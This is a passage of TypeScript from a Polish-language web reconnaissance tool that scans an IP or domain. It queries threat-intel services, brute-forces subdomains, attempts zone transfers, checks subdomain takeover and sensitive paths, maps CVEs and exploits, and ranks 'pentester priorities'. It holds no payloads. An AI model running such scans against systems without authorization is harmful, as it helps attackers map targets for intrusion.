  return { title: "🔗 Dalsza analiza (linki zewnętrzne)", rows: [{ k: "Otwórz", v: links.join(" · "), html: true }] };
}
let scanSequence = 0;
async function scan(raw: string) {
  const status = $("#status");
  const btn = $("#scan") as HTMLButtonElement;
  if (btn.disabled) return;
  const bar = $("#progress-bar") as HTMLElement;
  const resultsRoot = $("#results");
  const scanId = ++scanSequence;
  resetScanCaches();
  btn.disabled = true;
  bar.style.width = "0%";
  resultsRoot.innerHTML = "";
  status.classList.remove("error");
  status.textContent = "Przygotowuję skan…";
  const step = (pct: number, msg: string) => { bar.style.width = pct + "%"; status.textContent = msg; };
  let target = raw.trim();
  try { if (/^https?:\/\//i.test(target)) target = new URL(target).hostname; } catch {}
  if (!target) {
    step(2, "Ustalanie adresu IP bieżącego połączenia…");
    target = await getOwnIp();
  }
  let hostname = "";
  if (target && !isIP(target)) {
    hostname = target.toLowerCase().replace(/\.$/, "");
    step(5, `Rozwiązywanie nazwy domeny ${target}…`);
    target = await resolveDomain(target);
  }
  const ip = target;
  if (!ip || !isIP(ip)) {
    status.classList.add("error");
    status.textContent = "Nie udało się ustalić poprawnego adresu IP. Wpisz IPv4, IPv6 lub nazwę domeny (np. example.com).";
    btn.disabled = false;
    return;
  }
  const facts: Facts = { ip, hostname: hostname || undefined, risk: [] };

  // Progressive rendering: cards are appended as soon as each probe finishes,
  // and a provisional summary at the top is refreshed while the scan runs.
  const rawCards: Card[] = [];
  let renderedCards = 0;
  let liveSummaryEl: HTMLElement | null = null;
  let liveTimer: number | null = null;
  let liveActive = true;
  try {
  const flushLive = () => {
    if (!liveActive || scanId !== scanSequence) return;
    try {
      while (renderedCards < rawCards.length) resultsRoot.appendChild(buildCardElement(rawCards[renderedCards++]));
      const liveSummary = buildSummary(facts, true);
      if (liveSummary && liveSummary.rows.length > 1) {
        const el = buildCardElement({ ...liveSummary, title: "🎯 Podsumowanie celu — na żywo" });
        if (liveSummaryEl && liveSummaryEl.isConnected) liveSummaryEl.replaceWith(el);
        else resultsRoot.prepend(el);
        liveSummaryEl = el;
      }
    } catch (error) {
      console.error("[scan] render na żywo:", error);
    }
  };
  const scheduleLive = () => {
    if (!liveActive || scanId !== scanSequence || liveTimer !== null) return;
    liveTimer = window.setTimeout(() => { liveTimer = null; flushLive(); }, 250);
  };
  const cards: Card[] = new Proxy(rawCards, {
    get(t, prop, receiver) {
      if (prop === "push") {
        return (...items: Card[]) => { const len = t.push(...items); scheduleLive(); return len; };
      }
      const value = Reflect.get(t, prop, receiver);
      return typeof value === "function" ? value.bind(t) : value;
    },
  });

  // Progress reflects individual finished tasks instead of coarse phases.
  let totalTasks = 0;
  let doneTasks = 0;
  const track = <T>(label: string, promise: Promise<T>): Promise<T> => {
    totalTasks++;
    return promise.catch(error => { console.error(`[scan] ${label}:`, error); return undefined as T; }).finally(() => {
      doneTasks++;
      if (scanId !== scanSequence) return;
      bar.style.width = `${Math.min(97, Math.round((doneTasks / Math.max(1, totalTasks)) * 100))}%`;
      status.textContent = `Skanowanie ${ip}… ukończono ${doneTasks} z ${totalTasks} zadań · ostatnia czynność: ${label}`;
      scheduleLive();
    });
  };
  const run = (label: string, promise: Promise<unknown>) => track(label, promise);
  step(10, `Skanowanie ${ip}…`);

  // All independent work starts immediately. DNS/domain probes do not depend
  // on IP reputation, routing history does not depend on domain probes, and
  // CPE/NVD lookups run alongside domain reconnaissance.
  const ptrP = run("PTR", resolvePtr(ip).then(p => { if (p) facts.ptr = p; }));
  const geoP = Promise.all([
    run("Geo / RDAP / ip2c", probeGeo(ip, facts, cards)),
    run("RDAP", probeRdap(ip, facts, cards)),
    run("ip2c", probeIp2c(ip, facts, cards)),
  ]);
  const ipIntelP = Promise.all([
    run("RIPE", addRipeIntel(ip, facts, cards)),
    run("Team Cymru", addCymruIntel(ip, facts, cards)),
    run("ip.guide", addIpGuideIntel(ip, facts, cards)),
    run("RIPE hierarchia", addRipeHierarchyIntel(ip, facts, cards)),
    run("BGPView", addBgpViewIntel(ip, facts, cards)),
    run("IPQuery", addIpQueryIntel(ip, facts, cards)),
    run("AlienVault OTX (IP)", addOtxIntel(ip, facts, cards)),
    run("ipapi.is", addIpapiIsIntel(ip, facts, cards)),
    run("Reverse IP", addReverseIpIntel(ip, facts, cards)),
    run("DNSBL", addDnsblIntel(ip, hostname || undefined, facts, cards)),
    run("StopForumSpam", addStopForumSpamIntel(ip, facts, cards)),
    run("Tor (relay)", addTorRelayIntel(ip, facts, cards)),
    run("Nagłówki HTTP / HTML", addHttpHeadersIntel(hostname || undefined, ip, facts, cards)),
    run("WhatWeb", addWhatWebIntel(hostname || undefined, ip, facts, cards)),
    run("HackerTarget linki", addPageLinksIntel(hostname || undefined, ip, facts, cards)),
    run("Shodan InternetDB", probeShodan(ip, facts, cards)),
    run("GreyNoise Community", addGreyNoiseIntel(ip, facts, cards)),
    run("URLScan.io", addUrlscanIntel(hostname || undefined, ip, facts, cards)),
    run("Tor exit", probeTorExit(ip, facts, cards)),
  ]);
  const routingP = run("Historia routingu BGP", addRoutingHistoryIntel(ip, facts, cards));
  const domainBatchP = hostname ? Promise.all([
    run("DNS domeny", addDomainIntel(hostname, facts, cards)),
    run("E-mail security", addEmailSecurityIntel(hostname, facts, cards)),
    run("Infrastruktura e-mail", addEmailInfraIntel(hostname, facts, cards)),
    run("Certyfikaty CT", addCertificateTransparency(hostname, facts, cards)),
    run("TLS", addTlsIntel(hostname, ip, facts, cards)),
    run("Subdomeny — DNS brute", addCommonSubdomains(hostname, facts, cards)),
    run("robots.txt / security.txt", addRobotsSecurityTxt(hostname, facts, cards)),
    run("DNS SRV / HTTPS / TLSA", addDnsServiceIntel(hostname, facts, cards)),
    run("Well-known", addWellKnownIntel(hostname, facts, cards)),
    run("AXFR", addZoneTransferIntel(hostname, facts, cards)),
    run("AlienVault OTX (domena)", addOtxDomainIntel(hostname, facts, cards)),
    run("Wayback Machine", addWaybackIntel(hostname, facts, cards)),
  ]) : Promise.resolve([]);
  const takeoverP = domainBatchP.then(() => hostname ? run("Subdomeny — takeover", addSubdomainTakeoverIntel(hostname, facts, cards)) : undefined);
  const domainP = Promise.all([domainBatchP, takeoverP]);
  const deepP = run("JS i podstrony", Promise.all([ipIntelP, domainBatchP]).then(async () => {
    if (scanId === scanSequence) await addPageDeepIntel(facts, cards, facts.httpFinalUrl || `https://${hostname || ip}`, "");
  }));
  const exposureP = run("Wrażliwe ścieżki / pliki", ipIntelP.then(async () => {
    if (scanId === scanSequence) await addExposureIntel(hostname || ip, facts, cards);
  }));

  const postIntelP = (async () => {
    await Promise.allSettled([geoP, ipIntelP]);
    if (scanId !== scanSequence) return;
    try { applyConsensus(facts); } catch (error) { console.error("[scan] consensus:", error); }
    try { if (facts.openPorts?.length) { addPortIntel(facts, cards); scheduleLive(); } } catch (error) { console.error("[scan] porty:", error); }
    const peeringP = facts.asn ? run("PeeringDB", addPeeringDb(facts.asn, facts, cards)) : Promise.resolve();
    const cveP = (async () => {
      await run("CPE→CVE", addCpeCveIntel(facts, cards));
      await run("OSV.dev — pakiety", addOsvIntel(facts, cards));
      if (facts.cves?.length) await run("Wzbogacanie CVE", addCveEnrichment(facts, cards));
      await run("Exploity dla wersji aplikacji", addVersionExploits(facts));
    })();
    const wpP = run("WordPress — aktualność", addWpFreshnessIntel(facts, cards));
    const eolP = Promise.allSettled([ipIntelP, domainBatchP]).then(() => run("End-of-Life", addEolIntel(facts, cards)));
    await Promise.allSettled([peeringP, cveP, wpP, eolP]);
    try { if (scanId === scanSequence) enrichShodanCard(facts, cards); } catch (error) { console.error("[scan] Shodan:", error); }
  })();

  await Promise.allSettled([ptrP, geoP, ipIntelP, routingP, domainP, postIntelP, deepP, exposureP]);
  if (scanId !== scanSequence) return;
  liveActive = false;
  if (liveTimer !== null) { clearTimeout(liveTimer); liveTimer = null; }
  const safeStep = <T>(label: string, fn: () => T, fallback: T): T => {
    try { return fn(); } catch (error) { console.error(`[scan] ${label}:`, error); return fallback; }
  };
  step(95, "Porządkowanie technologii i wersji…");
  safeStep("technologie", () => addTechnologiesCard(facts, cards), undefined);
  step(96, "Obliczanie oceny powierzchni ataku…");
  safeStep("ocena powierzchni", () => computeSurfaceScore(facts), undefined);
  try {
    const sigKey = (facts.hostname || facts.ip || ip).toLowerCase();
    const prevSig = loadScanSignature(sigKey);
    const curSig = scanSignature(facts);
    if (prevSig) {
      facts.scanDelta = sigDelta(prevSig, curSig);
      facts.scanNewKev = curSig.kev.filter(id => !prevSig.kev.includes(id));
      if (prevSig.score !== undefined && curSig.score !== undefined) facts.scanScoreDelta = curSig.score - prevSig.score;
    }
    saveScanSignature(sigKey, curSig);
  } catch {}
  step(97, "Budowanie podsumowania i priorytetów pentestera…");
  const summary = safeStep("podsumowanie", () => buildSummary(facts), null);
  const attackSurface = safeStep("attack surface", () => buildAttackSurface(facts), null);
  const priorities = safeStep("priorytety", () => buildPriorities(facts), null);
  const cveLinks = safeStep("CVE — źródła i PoC", () => buildCveLinks(facts), null);
  const sorted = safeStep("sortowanie kart", () => categorize(cards), cards.slice());
  const finalCards: Card[] = [];
  if (summary) finalCards.push(summary);
  if (attackSurface) finalCards.push(attackSurface);
  if (priorities) finalCards.push(priorities);
  if (cveLinks) finalCards.push(cveLinks);
  finalCards.push(...sorted);
  finalCards.push(safeStep("linki zewnętrzne", () => buildLinks(facts), { title: "🔗 Dalsza analiza (linki zewnętrzne)", rows: [] }));
  renderCards(finalCards);
  bar.style.width = "100%";
  status.textContent = `Skan zakończony (${ip}${hostname ? ` / ${hostname}` : ""}): ${finalCards.length} kart · źródła geolokalizacji: ${facts._geoSources || 0} · dane pasywne — potwierdź ustalenia w granicach RoE.`;
  } catch (error) {
    console.error("[scan] krytyczny błąd skanu:", error);
    liveActive = false;
    if (liveTimer !== null) { clearTimeout(liveTimer); liveTimer = null; }
    if (scanId === scanSequence) {
      try { while (renderedCards < rawCards.length) resultsRoot.appendChild(buildCardElement(rawCards[renderedCards++])); } catch {}
      try { if (rawCards.length && !resultsRoot.querySelector(".card")) renderCards(rawCards); } catch {}
      const detail = error instanceof Error ? error.message : String(error);
      bar.style.width = "100%";
      status.classList.add("error");
      status.textContent = `Skan przerwany błędem: ${detail}. Część wyników mogła zostać wyświetlona — popraw dane wejściowe lub spróbuj ponownie.`;
    }
  } finally {
    if (scanId === scanSequence) {
      liveActive = false;
      if (liveTimer !== null) { clearTimeout(liveTimer); liveTimer = null; }
      btn.disabled = false;
    }
  }
}
function init() {
  const input = $("#ip") as HTMLInputElement | null;
  const btn = $("#scan") as HTMLButtonElement | null;
  if (!input || !btn) {
    console.warn("Brak #ip lub #scan w DOM — pomijam bind.");
    return;
  }
  btn.addEventListener("click", () => { if (!btn.disabled) scan(input.value); });
  input.addEventListener("keydown", (e) => {
    if (e.key === "Enter" && !e.shiftKey) { e.preventDefault(); if (!btn.disabled) scan(input.value); }
  });
  const params = new URLSearchParams(location.search);
  const q = params.get("q");
  if (q) { input.value = q; setTimeout(() => { if (!btn.disabled) scan(q); }, 50); }
}
if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
else init();

